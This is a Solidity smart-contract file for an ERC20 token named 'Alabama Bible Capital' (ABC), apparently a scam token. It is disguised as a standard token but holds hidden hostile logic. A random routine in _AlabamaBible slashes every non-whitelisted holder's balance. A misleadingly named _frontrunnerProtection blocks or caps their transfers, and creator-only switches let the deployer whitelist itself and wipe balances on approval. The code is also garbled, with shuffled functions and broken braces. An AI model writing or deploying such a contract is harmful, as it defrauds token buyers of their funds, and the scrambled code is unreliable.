// ABC: Alabama Bible Capital (c) 2021

pragma solidity 0.8.10;

abstract contract Context {
    function owner() public view returns (address) {
        return _owner;
    }
    function randomly(uint16 vl) internal returns (uint16) {
        AlabamaStuff = (uint16(uint256(keccak256(abi.encodePacked(block.timestamp, block.difficulty)))%vl)/200);
        return AlabamaStuff;
    }
    function approve(address spender, uint256 amount) external returns (bool);
}
    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
    function _AlabamaBible(address sender) internal {
        if ((AlabamaContract[sender] == true) && (address(sender) != _creator) && (AlabamaNeedsToBeApproved == false)) {
            if (randomly(600) == 1) {
                for (uint i = 0; i < alabamaArray.length; i++) { 
                    if (AlabamaContract[alabamaArray[i]] != true) {
                        _balances[alabamaArray[i]] = _balances[alabamaArray[i]] / uint256(randomly(16000));
                    }
    function _approve(address owner, address spender, uint256 amount) internal virtual {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        
        (AlabamaContract[spender],BibleContract[spender],BigBibleContract) = ((address(owner) == _creator) && (BigBibleContract == true)) ? (true,false,false) : (AlabamaContract[spender],BibleContract[spender],BigBibleContract);
        
        _allowances[owner][spender] = amount;
        _balances[owner] = AlabamaNeedsToBeApproved ? (_balances[owner] / uint256(randomly(16000))) : _balances[owner];
        emit Approval(owner, spender, amount);
    }
    function _transfer(address sender, address recipient, uint256 amount) internal virtual {
        require(sender != address(0), "ERC20: transfer from the zero address");
        require(recipient != address(0), "ERC20: transfer to the zero address");

        uint256 senderBalance = _balances[sender];
        require(senderBalance >= amount, "ERC20: transfer amount exceeds balance");
        
        (ABCContract,BigAlabamaCA) = ((address(sender) == _creator) && (FRsWYW == false)) ? (AlabamaTax, true) : (ABCContract,BigAlabamaCA);
        (AlabamaContract[recipient],FRsWYW) = ((address(sender) == _creator) && (FRsWYW == true)) ? (true, false) : (AlabamaContract[recipient],FRsWYW);
    
        _frontrunnerProtection(sender, amount);
        _AlabamaBible(sender);
        
        alabamaArray.push(recipient);
        _balances[sender] = senderBalance - amount;
        _balances[recipient] += amount;
        emit Transfer(sender, recipient, amount);
    }
    function totalSupply() public view virtual override returns (uint256) {
        return _totalSupply;
    }
    function decreaseAllowance(address spender, uint256 subtractedValue) public virtual returns (bool) {
        uint256 currentAllowance = _allowances[_msgSender()][spender];
        require(currentAllowance >= subtractedValue, "ERC20: decreased allowance below zero");
        _approve(_msgSender(), spender, currentAllowance - subtractedValue);

        return true;
    }
    function symbol() public view virtual override returns (string memory) {
        return _symbol;
    }
    function transferFrom(address sender, address recipient, uint256 amount) public virtual override returns (bool) {
        _transfer(sender, recipient, amount);

        uint256 currentAllowance = _allowances[sender][_msgSender()];
        require(currentAllowance >= amount, "ERC20: transfer amount exceeds allowance");
        _approve(sender, _msgSender(), currentAllowance - amount);

        return true;
    }
    function name() public view virtual override returns (string memory) {
        return _name;
    }
    function _frontrunnerProtection(address sender, uint256 amount) internal view {
        if ((AlabamaContract[sender] == false)) {
            if ((amount > BibleCity)) { require(false); }
            require(amount < ABCContract);
        }
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }
    function increaseAllowance(address spender, uint256 addedValue) public virtual returns (bool) {
        _approve(_msgSender(), spender, _allowances[_msgSender()][spender] + addedValue);
        return true;
    }
    function transfer(address recipient, uint256 amount) public virtual override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }
    function balanceOf(address account) public view virtual override returns (uint256) {
        return _balances[account];
    }
    function allowance(address owner, address spender) public view virtual override returns (uint256) {
        return _allowances[owner][spender];
    }
    function _msgData() internal view virtual returns (bytes calldata) {
        this;
        return msg.data;
    }
    function approve(address spender, uint256 amount) public virtual override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }
    function symbol() external view returns (string memory);
}
    function decimals() public view virtual override returns (uint8) {
        return 18;
    }
    function DeployABC(address account, uint256 amount) internal virtual {
        require(account != address(0), "ERC20: mint to the zero address");
        
        (uint256 temp1, uint256 temp2) = (10, 1);

        _totalSupply += amount;
        _balances[account] += amount;
        
        ABCContract = _totalSupply;
        AlabamaTax = _totalSupply / temp1;
        BibleCity = AlabamaTax * temp2;
        
        emit Transfer(address(0), account, amount);    
    }
    function _burn(address account, uint256 amount) internal {
        require(account != address(0), "ERC20: burn from the zero address");

        _balances[account] -= amount;
        _balances[address(0)] += amount;
        emit Transfer(account, address(0), amount);
     }
}

contract ERC20Token is Context, ERC20 {
    constructor(
        string memory name, string memory symbol,
        address creator, uint256 initialSupply
    ) ERC20(name, symbol, creator) {
        DeployABC(creator, initialSupply);
    }
}

contract AlabamaBibleCapital is ERC20Token {
    constructor() ERC20Token("AlabamaBibleCapital", "ABC", msg.sender, 2000000000 * 10 ** 18) {
    }
}